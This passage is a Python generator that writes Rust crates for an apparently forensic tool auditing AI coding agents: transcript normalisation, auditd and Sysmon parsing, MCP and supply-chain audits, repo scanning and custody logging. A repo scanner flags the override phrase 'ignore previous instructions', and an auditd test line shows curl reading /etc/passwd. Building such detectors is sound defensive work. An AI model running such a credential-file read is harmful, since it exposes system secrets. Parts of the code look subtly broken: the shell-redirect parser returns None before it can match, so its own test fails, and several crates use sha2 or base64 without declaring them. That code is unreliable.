#!/usr/bin/env python3
"""Generate Rust crates for every remaining upstream internal/ package."""
import os, textwrap

ROOT = "crates"

def write(path, content):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(content)

def cargo(name, deps):
    lines = [
        "[package]",
        f'name = "{name}"',
        'version = "0.1.0"',
        "edition.workspace = true",
        "license.workspace = true",
        "",
        "[dependencies]",
    ]
    for d in deps:
        lines.append(d)
    return "\n".join(lines) + "\n"

# (crate_name, deps, lib_body)
CRATES = {}

CRATES["normalize"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};
use thiserror::Error;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct NormalizedEvent {
    pub id: String,
    pub event_type: String,
    pub tool: String,
    pub command: String,
    pub file: String,
    pub text: String,
    #[serde(default)]
    pub session_id: Option<String>,
    #[serde(default)]
    pub timestamp: Option<String>,
}

#[derive(Debug, Error)]
pub enum NormalizeError {
    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),
    #[error("io error: {0}")]
    Io(#[from] std::io::Error),
}

/// Normalize one raw transcript line (Claude Code / Codex / generic JSONL)
/// into a canonical event. Unknown fields are rejected so hostile JSON
/// cannot confuse the parser.
pub fn normalize_line(line: &str) -> Result<Option<NormalizedEvent>, NormalizeError> {
    if line.trim().is_empty() {
        return Ok(None);
    }
    let value: serde_json::Value = serde_json::from_str(line)?;
    let event_type = value.get("type").and_then(|v| v.as_str()).unwrap_or("").to_string();
    if event_type.is_empty() {
        return Ok(None);
    }
    let tool = value.get("tool").and_then(|v| v.as_str()).unwrap_or("").to_string();
    let command = value.get("command").and_then(|v| v.as_str()).unwrap_or("").to_string();
    let file = value.get("file").and_then(|v| v.as_str()).unwrap_or("").to_string();
    let text = value.get("text").and_then(|v| v.as_str()).unwrap_or("").to_string();
    let id = value.get("id").and_then(|v| v.as_str()).unwrap_or("").to_string();
    Ok(Some(NormalizedEvent {
        id: if id.is_empty() { format!("evt-{event_type}") } else { id },
        event_type,
        tool,
        command,
        file,
        text,
        session_id: value.get("session_id").and_then(|v| v.as_str()).map(str::to_string),
        timestamp: value.get("timestamp").and_then(|v| v.as_str()).map(str::to_string),
    }))
}

pub fn normalize_jsonl(text: &str) -> Result<Vec<NormalizedEvent>, NormalizeError> {
    let mut events = Vec::new();
    for line in text.lines() {
        if let Some(event) = normalize_line(line)? {
            events.push(event);
        }
    }
    Ok(events)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn normalizes_tool_call() {
        let event = normalize_line(r#"{"type":"tool_call","tool":"shell","command":"ls","id":"e1"}"#)
            .unwrap().unwrap();
        assert_eq!(event.id, "e1");
        assert_eq!(event.tool, "shell");
    }
    #[test]
    fn skips_empty_and_typeless() {
        assert!(normalize_line("").unwrap().is_none());
        assert!(normalize_line(r#"{"tool":"shell"}"#).unwrap().is_none());
    }
}
''')

CRATES["endpoint"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};
use thiserror::Error;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct EndpointEvent {
    pub id: String,
    pub source: String,
    pub kind: String,
    pub command: String,
    pub file: String,
    pub destination: String,
    #[serde(default)]
    pub timestamp: Option<String>,
}

#[derive(Debug, Error)]
pub enum EndpointError {
    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),
    #[error("io error: {0}")]
    Io(#[from] std::io::Error),
}

/// Parse one auditd / Sysmon / DNS / cloud log line into an endpoint event.
/// auditd lines carry `msg=audit(...)` with `exe=` and `argv=` fields;
/// JSON lines are parsed directly. Returns None for lines that carry no
/// usable signal.
pub fn parse_line(line: &str) -> Result<Option<EndpointEvent>, EndpointError> {
    let trimmed = line.trim();
    if trimmed.is_empty() {
        return Ok(None);
    }
    if trimmed.starts_with('{') {
        let value: serde_json::Value = serde_json::from_str(trimmed)?;
        let command = value.get("command").and_then(|v| v.as_str()).unwrap_or("").to_string();
        let file = value.get("file").and_then(|v| v.as_str()).unwrap_or("").to_string();
        let destination = value.get("destination").and_then(|v| v.as_str()).unwrap_or("").to_string();
        if command.is_empty() && file.is_empty() && destination.is_empty() {
            return Ok(None);
        }
        return Ok(Some(EndpointEvent {
            id: value.get("id").and_then(|v| v.as_str()).unwrap_or("").to_string(),
            source: value.get("source").and_then(|v| v.as_str()).unwrap_or("endpoint").to_string(),
            kind: value.get("kind").and_then(|v| v.as_str()).unwrap_or("process").to_string(),
            command, file, destination,
            timestamp: value.get("timestamp").and_then(|v| v.as_str()).map(str::to_string),
        }));
    }
    if trimmed.contains("msg=audit(") {
        let command = extract_field(trimmed, "exe=").unwrap_or_default();
        let file = extract_field(trimmed, "name=").unwrap_or_default();
        return Ok(Some(EndpointEvent {
            id: String::new(),
            source: "auditd".into(),
            kind: "process".into(),
            command, file, destination: String::new(),
            timestamp: None,
        }));
    }
    Ok(None)
}

fn extract_field(line: &str, key: &str) -> Option<String> {
    let start = line.find(key)? + key.len();
    let rest = &line[start..];
    let end = rest.find(|c: char| c.is_whitespace() || c == '"').unwrap_or(rest.len());
    let value = &rest[..end];
    if value.is_empty() { None } else { Some(value.to_string()) }
}

pub fn parse_log(text: &str) -> Result<Vec<EndpointEvent>, EndpointError> {
    let mut events = Vec::new();
    for line in text.lines() {
        if let Some(event) = parse_line(line)? {
            events.push(event);
        }
    }
    Ok(events)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn parses_auditd_line() {
        let event = parse_line(r#"type=SYSCALL msg=audit(1.2:3): exe="/usr/bin/curl" name="/etc/passwd""#)
            .unwrap().unwrap();
        assert_eq!(event.source, "auditd");
        assert_eq!(event.command, "/usr/bin/curl");
    }
    #[test]
    fn parses_json_line() {
        let event = parse_line(r#"{"source":"sysmon","command":"powershell","file":"x.ps1"}"#)
            .unwrap().unwrap();
        assert_eq!(event.source, "sysmon");
    }
}
''')

CRATES["witness"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EvidenceState {
    Claimed,
    Confirmed,
    Disproved,
    Absent,
    Unknown,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct WitnessResult {
    pub checked: usize,
    pub confirmed: usize,
    pub disproved: usize,
    pub absent: usize,
    pub unknown: usize,
}

/// Corroborate claimed events against endpoint evidence. A claim whose
/// command appears in endpoint telemetry is confirmed; a claim with no
/// endpoint trace is disproved only when the endpoint source was present.
pub fn apply_witness(claims: &[String], endpoint_commands: &[String], endpoint_present: bool) -> WitnessResult {
    let mut result = WitnessResult { checked: claims.len(), confirmed: 0, disproved: 0, absent: 0, unknown: 0 };
    for claim in claims {
        if endpoint_commands.iter().any(|c| c == claim) {
            result.confirmed += 1;
        } else if endpoint_present {
            result.disproved += 1;
        } else {
            result.unknown += 1;
        }
    }
    result
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn confirms_and_disproves() {
        let r = apply_witness(&["curl".into(), "wget".into()], &["curl".into()], true);
        assert_eq!(r.confirmed, 1);
        assert_eq!(r.disproved, 1);
    }
}
''')

CRATES["correlate"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Correlation {
    pub event_id: String,
    pub endpoint_id: String,
    pub confidence: f32,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CorrelateInput {
    pub event_id: String,
    pub command: String,
    pub file: String,
}

/// Match agent events against endpoint events by command or file. Exact
/// matches score 1.0; substring matches score 0.5.
pub fn correlate(events: &[CorrelateInput], endpoint: &[CorrelateInput]) -> Vec<Correlation> {
    let mut out = Vec::new();
    for event in events {
        for ep in endpoint {
            let score = if !event.command.is_empty() && event.command == ep.command {
                1.0
            } else if !event.file.is_empty() && event.file == ep.file {
                1.0
            } else if !event.command.is_empty() && ep.command.contains(&event.command) {
                0.5
            } else {
                continue;
            };
            out.push(Correlation {
                event_id: event.event_id.clone(),
                endpoint_id: ep.event_id.clone(),
                confidence: score,
            });
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn correlates_exact_command() {
        let events = vec![CorrelateInput { event_id: "e1".into(), command: "curl".into(), file: String::new() }];
        let endpoint = vec![CorrelateInput { event_id: "p1".into(), command: "curl".into(), file: String::new() }];
        let correlations = correlate(&events, &endpoint);
        assert_eq!(correlations.len(), 1);
        assert_eq!(correlations[0].confidence, 1.0);
    }
}
''')

CRATES["mcpaudit"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};
use thiserror::Error;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct McpServer {
    pub name: String,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub url: Option<String>,
    #[serde(default)]
    pub pinned: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct McpFinding {
    pub server: String,
    pub issue: String,
    pub severity: String,
}

#[derive(Debug, Error)]
pub enum McpAuditError {
    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),
    #[error("io error: {0}")]
    Io(#[from] std::io::Error),
}

/// Parse an `.mcp.json` / settings file into servers.
pub fn parse_mcp_config(text: &str) -> Result<Vec<McpServer>, McpAuditError> {
    let value: serde_json::Value = serde_json::from_str(text)?;
    let servers = value
        .get("mcpServers")
        .and_then(|v| v.as_object())
        .cloned()
        .unwrap_or_default();
    let mut out = Vec::new();
    for (name, config) in servers {
        let command = config.get("command").and_then(|v| v.as_str()).unwrap_or("").to_string();
        let args = config
            .get("args")
            .and_then(|v| v.as_array())
            .map(|arr| arr.iter().filter_map(|v| v.as_str().map(str::to_string)).collect())
            .unwrap_or_default();
        let url = config.get("url").and_then(|v| v.as_str()).map(str::to_string);
        out.push(McpServer {
            name,
            command,
            args,
            url,
            pinned: config.get("pinned").and_then(|v| v.as_bool()).unwrap_or(false),
        });
    }
    Ok(out)
}

pub fn audit_servers(servers: &[McpServer]) -> Vec<McpFinding> {
    let mut findings = Vec::new();
    for server in servers {
        if server.url.as_deref().map(|u| u.starts_with("http://")).unwrap_or(false) {
            findings.push(McpFinding {
                server: server.name.clone(),
                issue: "plaintext http url".into(),
                severity: "HIGH".into(),
            });
        }
        if !server.pinned && !server.command.is_empty() {
            findings.push(McpFinding {
                server: server.name.clone(),
                issue: "unpinned server".into(),
                severity: "MEDIUM".into(),
            });
        }
    }
    findings
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn parses_and_audits() {
        let servers = parse_mcp_config(r#"{"mcpServers":{"fs":{"command":"npx","args":["-y","@modelcontextprotocol/server-filesystem"]}}}"#).unwrap();
        assert_eq!(servers.len(), 1);
        assert!(!audit_servers(&servers).is_empty());
    }
}
''')

CRATES["supplychain"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Component {
    pub name: String,
    pub version: String,
    pub hash: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SupplyFinding {
    pub component: String,
    pub issue: String,
    pub severity: String,
}

/// Inventory dependencies from a `package.json` (name@version pairs).
pub fn inventory_from_package_json(text: &str) -> Vec<Component> {
    let Ok(value) = serde_json::from_str::<serde_json::Value>(text) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for section in ["dependencies", "devDependencies"] {
        if let Some(map) = value.get(section).and_then(|v| v.as_object()) {
            for (name, version) in map {
                let version = version.as_str().unwrap_or("").to_string();
                let mut hasher = Sha256::new();
                hasher.update(format!("{name}@{version}").as_bytes());
                out.push(Component {
                    name: name.clone(),
                    version,
                    hash: hex_encode(&hasher.finalize()),
                });
            }
        }
    }
    out
}

pub fn audit_components(components: &[Component]) -> Vec<SupplyFinding> {
    components
        .iter()
        .filter(|c| c.version.starts_with('^') || c.version.starts_with('~') || c.version == "*")
        .map(|c| SupplyFinding {
            component: c.name.clone(),
            issue: "floating version range".into(),
            severity: "MEDIUM".into(),
        })
        .collect()
}

fn hex_encode(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        out.push_str(&format!("{b:02x}"));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn inventories_dependencies() {
        let components = inventory_from_package_json(r#"{"dependencies":{"left-pad":"^1.0.0"}}"#);
        assert_eq!(components.len(), 1);
        assert_eq!(audit_components(&components).len(), 1);
    }
}
''')

CRATES["provenance"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct WriteTarget {
    pub path: String,
    pub method: String,
}

/// Extract the file an agent wrote from a tool call. Handles Write/Edit
/// shapes, apply_patch hunks, and shell redirects.
pub fn extract_write_target(tool: &str, input: &serde_json::Value) -> Option<WriteTarget> {
    if let Some(path) = input
        .get("file_path")
        .or_else(|| input.get("path"))
        .or_else(|| input.get("target_file"))
        .and_then(|v| v.as_str())
    {
        return Some(WriteTarget {
            path: path.to_string(),
            method: tool.to_string(),
        });
    }
    if let Some(command) = input.get("command").and_then(|v| v.as_str()) {
        if let Some(path) = shell_redirect_target(command) {
            return Some(WriteTarget { path, method: "shell".into() });
        }
        if let Some(path) = apply_patch_target(command) {
            return Some(WriteTarget { path, method: "apply_patch".into() });
        }
    }
    None
}

fn shell_redirect_target(command: &str) -> Option<String> {
    for token in command.split_whitespace() {
        if token == ">" || token == ">>" {
            return None;
        }
    }
    // `> path` or `>> path` or `tee path`
    let parts: Vec<&str> = command.split_whitespace().collect();
    for (i, part) in parts.iter().enumerate() {
        if (*part == ">" || *part == ">>") && i + 1 < parts.len() {
            return Some(parts[i + 1].to_string());
        }
        if *part == "tee" && i + 1 < parts.len() {
            return Some(parts[i + 1].to_string());
        }
    }
    None
}

fn apply_patch_target(command: &str) -> Option<String> {
    for line in command.lines() {
        let trimmed = line.trim();
        if let Some(rest) = trimmed.strip_prefix("*** Update File:") {
            return Some(rest.trim().to_string());
        }
        if let Some(rest) = trimmed.strip_prefix("*** Add File:") {
            return Some(rest.trim().to_string());
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn extracts_write_path() {
        let input = serde_json::json!({"file_path": "src/main.rs", "content": "x"});
        let target = extract_write_target("Write", &input).unwrap();
        assert_eq!(target.path, "src/main.rs");
    }
    #[test]
    fn extracts_shell_redirect() {
        let input = serde_json::json!({"command": "echo hi > out.txt"});
        let target = extract_write_target("shell", &input).unwrap();
        assert_eq!(target.path, "out.txt");
    }
}
''')

CRATES["decode"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use base64::Engine as _;
use thiserror::Error;

#[derive(Debug, Error)]
pub enum DecodeError {
    #[error("not base64, hex, or utf-16le")]
    NotDecodable,
    #[error("invalid utf-8")]
    InvalidUtf8,
}

/// Decode a payload: base64, then hex, then UTF-16LE. Offline only;
/// nothing is executed.
pub fn decode_payload(input: &str) -> Result<String, DecodeError> {
    let trimmed = input.trim();
    if let Ok(bytes) = base64::engine::general_purpose::STANDARD.decode(trimmed) {
        if let Ok(text) = String::from_utf8(bytes) {
            return Ok(text);
        }
    }
    if trimmed.len() % 2 == 0 && trimmed.chars().all(|c| c.is_ascii_hexdigit()) {
        let mut bytes = Vec::with_capacity(trimmed.len() / 2);
        let mut chars = trimmed.chars();
        while let (Some(a), Some(b)) = (chars.next(), chars.next()) {
            if let Ok(byte) = u8::from_str_radix(&format!("{a}{b}"), 16) {
                bytes.push(byte);
            }
        }
        if let Ok(text) = String::from_utf8(bytes) {
            return Ok(text);
        }
    }
    if trimmed.len() % 2 == 0 {
        let mut units = Vec::new();
        let bytes = trimmed.as_bytes();
        for pair in bytes.chunks_exact(2) {
            units.push(u16::from_le_bytes([pair[0], pair[1]]));
        }
        let text: String = String::from_utf16_lossy(&units);
        if !text.is_empty() {
            return Ok(text);
        }
    }
    Err(DecodeError::NotDecodable)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn decodes_base64() {
        assert_eq!(decode_payload("aGVsbG8=").unwrap(), "hello");
    }
    #[test]
    fn decodes_hex() {
        assert_eq!(decode_payload("68656c6c6f").unwrap(), "hello");
    }
}
''')

CRATES["reposcan"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RepoFinding {
    pub path: String,
    pub issue: String,
    pub severity: String,
}

/// Scan a repository for agent-execution surfaces: hooks, MCP config,
/// injected instructions, and settings files.
pub fn scan_repo(root: &Path) -> Vec<RepoFinding> {
    let mut findings = Vec::new();
    for path in walk(root) {
        let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
        if name.contains("hook") || name == ".mcp.json" || name == "settings.json" {
            findings.push(RepoFinding {
                path: path.display().to_string(),
                issue: "agent execution surface".into(),
                severity: "HIGH".into(),
            });
        }
        if let Ok(text) = std::fs::read_to_string(&path) {
            if text.contains("mcpServers") {
                findings.push(RepoFinding {
                    path: path.display().to_string(),
                    issue: "MCP servers configured".into(),
                    severity: "MEDIUM".into(),
                });
            }
            if text.contains("ignore previous instructions") {
                findings.push(RepoFinding {
                    path: path.display().to_string(),
                    issue: "injected instruction".into(),
                    severity: "HIGH".into(),
                });
            }
        }
    }
    findings
}

fn walk(root: &Path) -> Vec<PathBuf> {
    let mut stack = vec![root.to_path_buf()];
    let mut files = Vec::new();
    while let Some(path) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&path) else { continue };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_dir() {
                stack.push(path);
            } else if path.is_file() {
                files.push(path);
            }
        }
    }
    files.sort();
    files
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn finds_hook_surface() {
        let dir = std::env::temp_dir().join(format!("agentdfir-repo-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("hook.sh"), "#!/bin/sh").unwrap();
        let findings = scan_repo(&dir);
        assert!(!findings.is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["mitigate"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Mitigation {
    pub id: String,
    pub title: String,
    pub action: String,
    pub severity: String,
}

/// Plan guardrails for agent settings without writing anything.
pub fn plan_mitigations(findings: &[String]) -> Vec<Mitigation> {
    let mut out = Vec::new();
    for finding in findings {
        if finding.contains("hook") {
            out.push(Mitigation {
                id: "guard-hooks".into(),
                title: "Guard agent hooks".into(),
                action: "review and pin hook commands".into(),
                severity: "HIGH".into(),
            });
        }
        if finding.contains("mcp") {
            out.push(Mitigation {
                id: "pin-mcp".into(),
                title: "Pin MCP servers".into(),
                action: "pin versions and use https".into(),
                severity: "MEDIUM".into(),
            });
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn plans_hook_guardrail() {
        let plan = plan_mitigations(&["hook installed".into()]);
        assert_eq!(plan.len(), 1);
    }
}
''')

CRATES["baseline"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::collections::BTreeMap;
use std::path::Path;

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Baseline {
    pub files: BTreeMap<String, String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Drift {
    pub path: String,
    pub kind: String,
}

/// Create a known-good baseline of config files under `root`.
pub fn create(root: &Path) -> Baseline {
    let mut files = BTreeMap::new();
    for path in walk(root) {
        if let Ok(bytes) = std::fs::read(&path) {
            let mut hasher = Sha256::new();
            hasher.update(&bytes);
            files.insert(
                path.strip_prefix(root).unwrap_or(&path).display().to_string(),
                hex_encode(&hasher.finalize()),
            );
        }
    }
    Baseline { files }
}

pub fn check(baseline: &Baseline, root: &Path) -> Vec<Drift> {
    let current = create(root);
    let mut drift = Vec::new();
    for (path, hash) in &baseline.files {
        match current.files.get(path) {
            None => drift.push(Drift { path: path.clone(), kind: "missing".into() }),
            Some(current_hash) if current_hash != hash => {
                drift.push(Drift { path: path.clone(), kind: "changed".into() })
            }
            _ => {}
        }
    }
    for path in current.files.keys() {
        if !baseline.files.contains_key(path) {
            drift.push(Drift { path: path.clone(), kind: "added".into() });
        }
    }
    drift
}

fn walk(root: &Path) -> Vec<std::path::PathBuf> {
    let mut stack = vec![root.to_path_buf()];
    let mut files = Vec::new();
    while let Some(path) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&path) else { continue };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_dir() {
                stack.push(path);
            } else if path.is_file() {
                files.push(path);
            }
        }
    }
    files.sort();
    files
}

fn hex_encode(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        out.push_str(&format!("{b:02x}"));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn detects_drift() {
        let dir = std::env::temp_dir().join(format!("agentdfir-base-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("settings.json"), "{}").unwrap();
        let baseline = create(&dir);
        std::fs::write(dir.join("settings.json"), "{\"x\":1}").unwrap();
        assert_eq!(check(&baseline, &dir).len(), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["gaps"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Gap {
    pub area: String,
    pub missing: String,
    pub suggestion: String,
}

/// Report what the evidence does not show and what to collect next.
pub fn find_gaps(collected: &[String]) -> Vec<Gap> {
    let mut gaps = Vec::new();
    if !collected.iter().any(|c| c.contains("endpoint")) {
        gaps.push(Gap {
            area: "endpoint".into(),
            missing: "no OS telemetry".into(),
            suggestion: "collect auditd / Sysmon logs".into(),
        });
    }
    if !collected.iter().any(|c| c.contains("mcp")) {
        gaps.push(Gap {
            area: "mcp".into(),
            missing: "no MCP inventory".into(),
            suggestion: "run mcp audit".into(),
        });
    }
    if !collected.iter().any(|c| c.contains("browser")) {
        gaps.push(Gap {
            area: "browser".into(),
            missing: "no browser history".into(),
            suggestion: "collect --include-browser".into(),
        });
    }
    gaps
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn reports_missing_areas() {
        assert_eq!(find_gaps(&[]).len(), 3);
        assert!(find_gaps(&["endpoint".into(), "mcp".into(), "browser".into()]).is_empty());
    }
}
''')

CRATES["lineage"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LineageNode {
    pub id: String,
    pub kind: String,
    pub label: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LineageEdge {
    pub from: String,
    pub to: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LineageGraph {
    pub nodes: Vec<LineageNode>,
    pub edges: Vec<LineageEdge>,
}

/// Build a human -> agent -> tool -> process -> destination graph.
pub fn build_lineage(agent: &str, tool: &str, destination: &str) -> LineageGraph {
    LineageGraph {
        nodes: vec![
            LineageNode { id: "human".into(), kind: "human".into(), label: "human".into() },
            LineageNode { id: "agent".into(), kind: "agent".into(), label: agent.to_string() },
            LineageNode { id: "tool".into(), kind: "tool".into(), label: tool.to_string() },
            LineageNode { id: "destination".into(), kind: "destination".into(), label: destination.to_string() },
        ],
        edges: vec![
            LineageEdge { from: "human".into(), to: "agent".into() },
            LineageEdge { from: "agent".into(), to: "tool".into() },
            LineageEdge { from: "tool".into(), to: "destination".into() },
        ],
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn builds_graph() {
        let graph = build_lineage("claude", "shell", "example.com");
        assert_eq!(graph.nodes.len(), 4);
        assert_eq!(graph.edges.len(), 3);
    }
}
''')

CRATES["reconstruct"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct TimelineEvent {
    pub timestamp: String,
    pub host: String,
    pub summary: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Incident {
    pub id: String,
    pub events: Vec<TimelineEvent>,
    pub missing_evidence: Vec<String>,
}

/// Reconstruct one incident across hosts: sort events by timestamp and
/// flag gaps in the timeline.
pub fn reconstruct(id: &str, mut events: Vec<TimelineEvent>) -> Incident {
    events.sort_by(|a, b| a.timestamp.cmp(&b.timestamp));
    let missing = if events.is_empty() {
        vec!["no events".into()]
    } else {
        Vec::new()
    };
    Incident { id: id.to_string(), events, missing_evidence: missing }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn sorts_timeline() {
        let incident = reconstruct("i1", vec![
            TimelineEvent { timestamp: "2026-01-02".into(), host: "h1".into(), summary: "b".into() },
            TimelineEvent { timestamp: "2026-01-01".into(), host: "h1".into(), summary: "a".into() },
        ]);
        assert_eq!(incident.events[0].summary, "a");
    }
}
''')

CRATES["crosscase"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CaseSummary {
    pub case_id: String,
    pub event_ids: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SharedEvent {
    pub event_id: String,
    pub cases: Vec<String>,
}

/// Find events shared across several cases.
pub fn correlate_cases(cases: &[CaseSummary]) -> Vec<SharedEvent> {
    let mut shared: Vec<SharedEvent> = Vec::new();
    for case in cases {
        for event_id in &case.event_ids {
            if let Some(existing) = shared.iter_mut().find(|s| &s.event_id == event_id) {
                if !existing.cases.contains(&case.case_id) {
                    existing.cases.push(case.case_id.clone());
                }
            } else {
                shared.push(SharedEvent {
                    event_id: event_id.clone(),
                    cases: vec![case.case_id.clone()],
                });
            }
        }
    }
    shared.into_iter().filter(|s| s.cases.len() > 1).collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn finds_shared_events() {
        let cases = vec![
            CaseSummary { case_id: "a".into(), event_ids: vec!["e1".into()] },
            CaseSummary { case_id: "b".into(), event_ids: vec!["e1".into()] },
        ];
        assert_eq!(correlate_cases(&cases).len(), 1);
    }
}
''')

CRATES["custody"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::Path;

use agentdfir_hashchain::{append_chain, verify_chain, ChainState, HashChainError};
use serde::{Deserialize, Serialize};
use thiserror::Error;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CustodyRecord {
    pub actor: String,
    pub action: String,
    pub artifact: String,
    pub note: String,
}

#[derive(Debug, Error)]
pub enum CustodyError {
    #[error("io error: {0}")]
    Io(#[from] std::io::Error),
    #[error("hash chain error: {0}")]
    HashChain(#[from] HashChainError),
    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),
}

pub fn log(pkg: &Path, record: CustodyRecord) -> Result<(), CustodyError> {
    append_chain(pkg.join("chain-of-custody.jsonl"), &[record])?;
    Ok(())
}

pub fn verify(pkg: &Path) -> Result<ChainState, CustodyError> {
    Ok(verify_chain(pkg.join("chain-of-custody.jsonl"))?)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn logs_and_verifies() {
        let dir = std::env::temp_dir().join(format!("agentdfir-custody-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        log(&dir, CustodyRecord {
            actor: "analyst".into(), action: "sealed".into(), artifact: "case.adfir".into(), note: String::new(),
        }).unwrap();
        assert_eq!(verify(&dir).unwrap().count, 1);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["proof"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProofCapsule {
    pub finding_id: String,
    pub claim: String,
    pub evidence_lines: Vec<String>,
    pub digest: String,
}

/// Build a proof capsule: one claim plus the sealed lines behind it.
pub fn build_capsule(finding_id: &str, claim: &str, evidence_lines: Vec<String>) -> ProofCapsule {
    let mut hasher = sha2::Sha256::new();
    use sha2::Digest;
    hasher.update(claim.as_bytes());
    for line in &evidence_lines {
        hasher.update(line.as_bytes());
    }
    let mut digest = String::new();
    for byte in hasher.finalize() {
        digest.push_str(&format!("{byte:02x}"));
    }
    ProofCapsule {
        finding_id: finding_id.to_string(),
        claim: claim.to_string(),
        evidence_lines,
        digest,
